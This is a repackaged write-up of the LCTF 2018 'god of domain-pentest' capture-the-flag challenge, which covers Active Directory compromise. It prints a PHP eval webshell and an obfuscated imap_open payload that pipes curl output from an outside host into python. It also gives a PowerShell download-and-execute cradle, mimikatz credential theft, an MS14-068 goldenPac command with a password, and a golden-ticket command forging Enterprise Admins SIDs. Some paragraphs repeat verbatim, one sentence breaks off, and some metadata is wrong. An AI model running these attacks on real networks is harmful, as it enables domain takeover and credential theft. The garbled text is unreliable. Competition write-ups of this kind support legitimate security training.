# god of domain-pentest writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2A134FC7F9CACF77`
> Repository: LCTF/LCTF2018
> Original path: Writeup/god of domain-pentest/README.md
> Source: https://github.com/LCTF/LCTF2018/blob/8247f7bd25e9d2e3b4e7fbc3932a8ce5291a3913/Writeup/god%20of%20domain-pentest/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** LCTF 2018
**Difficulty:** 

## Description

入口很简洁，一上来就给了你一个一句话木马，但是看一下phpinfo会发现我限制了严格的disable_function和open_basedir 这里首先我们最终目的是bypass open_basedir，查看任意目录的文件，但是常用的方法我都禁止了，所以解决问题还得回到bypass disable_function,这里丢一个最新的bypass方式 可以通过这个payload反弹shell /var/www/ew.txt 这里提供了10个socks5 端口代理，供各位师傅代理进内网，

## Concept

入口很简洁，一上来就给了你一个一句话木马，但是看一下phpinfo会发现我限制了严格的disable_function和open_basedir 这里首先我们最终目的是bypass open_basedir，查看任意目录的文件，但是常用的方法我都禁止了，所以解决问题还得回到bypass disable_function,这里丢一个最新的bypass方式 可以通过这个payload反弹shell /var/www/ew.txt 这里提供了10个socks5 端口代理，供各位师傅代理进内网，

## Objective

Reproduce the documented solution for god of domain-pentest writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 入口
- 解法一
- 子域-PC
- 子域-域控

## Tools

python

## Phases

### analysis: 入口

首先代码如下

```php
<?php
highlight_file(__FILE__);
$lshell=$_GET['lshell'];
eval($lshell);
var_dump($lshell);
NULL
```

### analysis: 解法一

入口很简洁，一上来就给了你一个一句话木马，但是看一下phpinfo会发现我限制了严格的disable_function和open_basedir 这里首先我们最终目的是bypass open_basedir，查看任意目录的文件，但是常用的方法我都禁止了，所以解决问题还得回到bypass disable_function,这里丢一个最新的bypass方式 可以通过这个payload反弹shell /var/www/ew.txt 这里提供了10个socks5 端口代理，供各位师傅代理进内网，

**Expected:** https://github.com/Bo0oM/PHP_imap_open_exploit
...
%24server%20%3D%20%22x%20-oProxyCommand%3Decho%5CtY3VybCB2cHMucHVwaWxlcy5jb218cHl0aG9u%7Cbase64%5Ct-d%7Csh%7D%22%3B%0Aimap_open(%27%7B%27.%24server.%27%3A143%2Fimap%7DINBOX%27%2C%20%27%27%2C%20%27%27)%20or%20die(%22%5Cn%5CnError%3A%20%22.imap_last_error())%3B

### analysis: 子域-PC

这里有两种方式可以getshell 1. proxychains4 代理一下nmap扫内网，发现172.21.0.8开放了80端口，访问一看是个内网的phpstudy，那就可以用默认密码root，root登录phpmyadmin，修改general log为ON，general log file为C:\phpStudy/PHPTutorial/WWW/xxxx.php 可以getshell 2. ms17-010直接打 getshell后打开cmd使用cobaltstrike的payload !()[https://pupiles-1253357925.cos.ap-chengdu.myqcloud.com/lctf2018/Snipaste_2018-11-18_17-52-09.png] 在shell上执行，可以得到回弹的shell 查看下权限是本地管理员权限，那么可以直接用mimikatz抓取密码 !()[https://pupiles-1253357925.cos.ap-chengdu.myqcloud.com/lctf2018/Snipaste_2018-11-18_17-5

**Expected:** powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://{target_ip}:8000/aaa'))"

### analysis: 子域-域控

通过 可以得到子域域控的ip地址 收集域控信息 可以得到域控的hostname 一切准备妥当后，我们可以尝试一下ms14-068拿子域域控 getshell

```bash
python goldenPac.py -dc-ip {target_ip} -target-ip {target_ip} web.lctf.com/buguake:'xdsec@lctf2018'@sub-dc
```

**Expected:** ipconfig /all
...
{target_ip}
...
nltest /dsgetdc:web.lctf.com

### analysis: 父域-域控

老规矩通过 可以得到父域域控的ip地址 收集父域域控的信息 这里是本题重要的一个考点，修复了14-068，想拿父域域控需要设计到跨域渗透的问题。所以我们可以利用域信任关系的漏洞进行攻击 参考资料http://www.4hou.com/technology/10049.html 如文中提到 我们可以通过设置一个用户的sidHistory 或 ExtraSids为“Enterprise Admins”SID，也就是企业管理员组的SID(企业管理员组由每个域的域管组成),这样当我们尝试访问一个新的资源时，如果SID或SID历史记录匹配，则根据ACL中指定的访问权限授予我们访问权限。 那么我们应该如何伪造这个sid history呢，这里我们就用到了黄金票据（一种有效的TGT Kerberos票据，因为它是由域Kerberos帐户（KRBTGT）加密和签名的）的原理，只要我们能获得域账户krbtgt的hash值，便可以对其任意域用户的sid history进行操控。 参考链接:https://www.cnblogs.com/backlion/p/8127868.html 获取子域和父域的sid

**Expected:** ipconfig /all
...
{target_ip}
...
nltest /dsgetdc:lctf.com
...
由于信任在Active Directory林中工作原理的原因，sidHistory属性（PAC中的“ExtraSids”）在林的域内比较重要，因为这些SID在“SID筛选”保护的跨域引用中未被滤除掉。因此，将其sidHistory 或 ExtraSids设置为“Enterprise Admins”SID（仅存在于林根中的域用户组）的子域中的任何用户将有效地工作，就好像他们是企业管理员一样。正如微软已经知道这是一个问题，而且至少从 2005年的ITPro Windows文章以及几乎可以肯定之前的知识已经完全公开，sidHistory 是一个非常难以修改的受保护的属性。
...
kerberos::golden /admin:administrator /domain:web.lctf.com /sid:S-1-5-21-508737280-3758319117-1445457868 /sids:S-1-5-21-35370905-2178818314-1839806818-519 /krbtgt:42cb5299c2e40ad7d04cb2d7d16f3a46 /startoffset:0 /endin:600 /renewmax:10000 /ptt

## Source

- Repository: `LCTF/LCTF2018`
- Path: `Writeup/god of domain-pentest/README.md`
- Commit: `8247f7bd25e9d2e3b4e7fbc3932a8ce5291a3913`
- URL: https://github.com/LCTF/LCTF2018/blob/8247f7bd25e9d2e3b4e7fbc3932a8ce5291a3913/Writeup/god%20of%20domain-pentest/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
